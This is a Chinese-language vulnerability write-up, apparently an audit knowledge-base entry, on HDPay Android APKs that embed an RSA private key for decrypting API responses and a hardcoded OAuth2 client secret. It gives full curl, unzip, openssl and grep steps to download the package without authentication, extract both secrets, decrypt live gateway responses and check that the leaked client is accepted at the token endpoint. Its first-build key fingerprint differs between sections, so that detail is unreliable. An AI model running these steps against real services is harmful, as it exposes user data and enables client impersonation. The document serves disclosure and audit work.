# HDPay 官方 Android 安装包内嵌 API 解密 RSA 私钥 + 硬编码 OAuth2 client 凭据（多构建）

> 通用化写法：`<DLHOST>` = 客户端分发站，`<APKCDN>` = 实际放 APK 的第三方分发域，`<HOST>` = 主站。
> 所有密钥/口令一律从目标**本次**下载的包现取，不要跨版本/跨站套用（密钥会轮换，且不同品牌站不是同一把）。

## 1. 结论

1. 分发入口 `/download/data` **未鉴权**，直接下发 `{"Android":..., "IOS":..., "h5Url":..., "Call":...}`（base64 包裹的 JSON）。Android 安装包无需 token、无需登录即可下载（APK 直链上的 `?token=` 必填但内容任意）。
2. 安装包（包名形如 `com.<brand>`，React Native/Hermes，未加固）在 `assets/api_private.pem` 中以 **PEM 明文**携带 API 响应解密用 RSA-1024 私钥（PKCS#8）。存在两种打包形态：848B 带标准 PEM 头；915B 且头部标签误写为 `-----BEGIN CERTIFICATE-----`（内容仍是 PKCS#8 PrivateKeyInfo）。
3. 首构建（finding 566）中该私钥与 **Web 前端 bundle 里的 `API_PRIVATE_KEY` 逐字节相同**（配对公钥也相同）——即「服务端 API 响应加密」这条控制，在 Web 与 App 两条公开制品面上同时泄露；该私钥已实测可解密网关 `/auth/policy/officialWebsite` 的真实 RSA 密文响应。
4. `assets/index.android.bundle` / `classes*.dex` 同时硬编码 OAuth2 client 凭据（`BASIC_TOKEN` 的 base64，解码即 `client_id:client_secret`），可冒充该 client 调 `/auth/oauth/token`。
5. 同日 17:11 的第二构建（finding 863）**换成了另一把 RSA-1024 私钥**（公钥 DER sha256 `611198d1…`，与首构建 `e9864818…`、365 侧 `31b6d7e3…` 均不同），但「私钥进包」的缺陷完全没修 —— 说明这是流程性打包卫生问题，不是一次性疏忽。
6. 因此：任何能下载公开安装包的人都能拿到私钥，可离线解密该构建对应的 API 加密响应、复刻客户端身份。「API 加密」不构成机密性控制（C:I 全失）。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 分发域可达；Cloudflare 前置时裸 curl 会吃 managed challenge（403），须带浏览器 UA + `Accept`/`Accept-Language`；有 TUN/系统代理必须 `--noproxy '*'` |
| 工具 | curl / unzip / strings / base64 / openssl / python3（`pycryptodome` 或 `cryptography`） |
| 账号 | 零账号、零 Cookie、零 Token |
| 边界 | 只做离线解包与只读验真；不要安装/运行 APK；不要用该 client 跑口令凭据强度验证或写接口（需单独授权） |

## 3. 复现步骤

### 3.1 从分发接口拿下载地址

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -s -L --noproxy '*' -H "User-Agent: $UA" \
     -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' \
     -H 'Accept-Language: en-US,en;q=0.9' \
     https://<DLHOST>/download/data | base64 -d
# 期望: {"Android":"https://<APKCDN>/<name>.apk","IOS":"https://...","h5Url":"https://...","Call":"https://..."}
# 也可能 Android 字段是一个 .html 下载页，页内 JS 再拼 <name>.apk?token=<随机值>
```

判据：HTTP 200 + 解出的 JSON 里 Android 字段能落到一个可直接 GET 的 `.apk`。`/download` 原本多是 301 到 `/download/` 的下载页，token 之类的参数通常**不是必需**（内容任意）。

### 3.2 取包

```bash
curl -sk --noproxy '*' -H "User-Agent: $UA" -o app.apk 'https://<APKCDN>/<name>.apk?token=anything'
file app.apk ; ls -l app.apk ; head -c4 app.apk | xxd ; md5sum app.apk
```

判据：`Content-Type: application/vnd.android.package-archive`，大小几十 MB，魔数 `PK\x03\x04`，且本地 md5 与响应头 `ETag` 一致（不一致 = 被代理/挑战页换了包）。

### 3.3 取内嵌私钥

```bash
unzip -l app.apk | grep -iE 'api_(private|public)\.pem|index\.android\.bundle'
unzip -p app.apk assets/api_private.pem
```

判据（必须两步都成立才算数）：

- 文件是 PEM 包裹的 base64（848B 常见）或裸 base64/头标签写错的 915B 变体；
- 能被标准库/openssl 导入：

```bash
sed -e '/-----BEGIN/d' -e '/-----END/d' assets/api_private.pem | tr -d '\r\n ' | base64 -d > priv.der
xxd priv.der | head -3        # PKCS#8: 30 82 02 7x 02 01 00
openssl pkey -inform DER -in priv.der -noout -text
openssl pkey -inform DER -in priv.der -pubout -outform DER | sha256sum   # 构建/品牌指纹
```

必须看到 `Private-Key: (1024 bit)` 且含 `modulus/privateExponent/prime1/prime2/exponent1/exponent2/coefficient`。只有 `modulus+publicExponent`（是公钥）、或导入失败（示例文本/占位符）= **不成立**。

### 3.4 取 OAuth2 client 凭据

```bash
unzip -p app.apk assets/index.android.bundle > b.js     # Hermes 层，头 4 字节常见 c6 1f bc 03
strings -a b.js | grep -oE 'aGRhcHA6[A-Za-z0-9]*'       # 'hdapp:' 的 base64 前缀，按实际 client_id 换
unzip -o app.apk 'classes*.dex' -d dex
strings -a dex/classes*.dex | grep -oE 'aGRhcHA6[A-Za-z0-9]*'
printf %s '<命中串>' | base64 -d                          # → client_id:client_secret
```

同名常量通常就叫 `BASIC_TOKEN`。两项（bundle 与 dex）都扫一遍，有的构建只在一处留（第二构建即未在该包内发现 client 凭据）。

### 3.5 验真（缺一不可）

1. **私钥可用性**：用它去解网关返回的 RSA 密文——响应 body 为纯 base64 且长度 % 密钥块长（1024bit=128B）== 0，按块 `PKCS1_v1_5.decrypt` 拼接后 urldecode，得明文 JSON。解得出即证明「响应加密对任何下包者透明」。
2. **与 Web 端同一把**（可选强证据）：把 Web 主 bundle 里 grep 到的 `API_PRIVATE_KEY` 与本 pem 做逐字节/哈希比对，`priv sha256` 与 `pub sha256` 双双相等即同一密钥对。
3. **client 有效性**：`Authorization: Basic <client_id:secret>` 调 `/auth/oauth/token`（`grant_type=password`，随便一个不存在手机号）→ 回业务错误（如「请使用手机号登陆」）而非 `401/invalid_client`，说明该 client 被网关接受。

### 3.6 包身份确认（报告用）

```bash
strings -a dex/classes*.dex | grep -E 'Lcom/[a-z0-9]+/MainApplication;|Lcom/[a-z0-9]+/MainActivity;'
# 资源里查应用名（HDPay 等），确认是官方包而非仿冒/渠道马甲
```

## 4. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| `/download/data` 返回 403 或 challenge HTML | Cloudflare managed challenge；补浏览器 UA + Accept/Accept-Language，或换同后端镜像域；先做一次不带这些头的对照确认 |
| 200 但 body 是 HTML 挑战页 / md5 与 ETag 不符 | 走了系统代理；加 `--noproxy '*'`（requests: `Session.trust_env=False`），或换直接出网节点 |
| `base64 -d` 报错 | 有的实现是 base64url 或先去 padding；先 `tr -d '\r\n '`，必要时 `tr '_-' '/+'` |
| `unzip` 找不到 `assets/api_private.pem` | 拿的是渠道包、旧版本或被加固的包；换官方渠道包，或 `unzip -l` 全量看 `assets/` 下其它 `.pem/.cer/.bin` |
| `grep -i 'BEGIN PRIVATE'` 无命中 | 本产品常见裸 base64 或头标签误写为 `BEGIN CERTIFICATE`；看 `unzip -l` 而非 grep 头 |
| 私钥导入失败 | 是公钥/证书或示例文本，不是私钥；用 `has_private()` 或看 `openssl -text` 输出判定 |
| 私钥解不开真实响应 | 密钥已轮换（同产品同日两个构建就是两把不同私钥）；必须重新下包现取，不要跨版本/跨站复用 |
| bundle 里 strings 全是乱码 | Hermes 字节码；`strings` 仍能命中 base64 常量，若不行先 hermes-dec 反编译再 grep |
| OAuth client 回 401 | client 已更替或该构建未带；从本次包重取，别套用历史值 |

## 5. 与相关条目的关系

- 同产品 Web 侧：`hdpay-bundle-hardcoded-rsa-privatekey-basic-token-encrypt-en`（kb id 39485）——同一条加密信封协议、首构建为**同一把密钥对**、同一组 client 凭据。
- 同族不同品牌（365 侧）：`365wallet-android-apk-assets-apiprivatepem-rsa1024-barebase6`（kb 39721）——365qb.apk 为 844B 裸 base64 私钥、公钥指纹 `31b6d7e3…`，未验线上可用性。
- 本条补的是**制品分发面**：`/download/data`（及直链 `?token=` 任意值）未鉴权 + APK 打包卫生（私钥随包分发）。审计时应并列引用，证明「不是单点疏忽，而是密钥在全部公开制品里复用/轮换」。

## 6. 同链第二构建：私钥随构建轮换，缺陷未修复（finding 863）

2026-11-19 17:11 发布的另一份 `HDpay.apk`（同一 `/download/data` 清单 → 同一 APK CDN 域，`?token=<任意值>`）：

| 项 | 首构建（finding 566） | 第二构建（finding 863） | 365 侧（finding 804） |
|---|---|---|---|
| APK 大小 | 60,944,397B | 60,898,690B | ~60.1MB |
| APK 标识 | sha256 b9788c52… | ETag/md5 7b608102637deae7026a2717aa33ffef | — |
| pem 文件 | 848B，标准 PEM 头 | 915B，头标签误写 `BEGIN CERTIFICATE` | 844B，裸 base64 |
| PKCS#8 DER | — | 633B（`30 82 02 77 02 01 00…`） | 633B（`30 82 02 75…`） |
| 公钥 DER sha256 | 8b049243… | **611198d1 5d0f59d1 711fef7f 5f0fd5d5 dacd4d42 30329682 bbc53dac 33178fc8** | 31b6d7e3… |
| 私钥解析 | 与 Web bundle 同把，实测可解网关密文 | openssl 解析成功，**未取得配对线上密文/签名，不声称绕过** | 未验活 |
| 其他凭据 | OAuth2 client（bundle+dex） | 未发现 BIP39/64hex/WIF/keystore，无 AppSecret/accessKey/OSS/STS/Basic | — |
| dex 用法线索 | api_private.pem / SHA256withRSA / RSA/ECB/PKCS1Padding | 同上三串均命中 | 同上 |

**审计含义**：同一分发链下不同构建各自带一把**不同**的 RSA-1024 私钥，说明每次构建都会生成/打包私钥但从未移除。发现任何一版就必须逐版现取验证，不能拿旧指纹（`e9864818…`/`31b6d7e3…`）判定新包。

**证伪条件**：若 `assets/api_private.pem` 解析失败（非有效 RSA 私钥）或该文件仅为占位/公钥，则该构建结论不成立——第二构建实测 `openssl pkey -inform DER -noout -text` 成功输出完整私钥参数，故成立。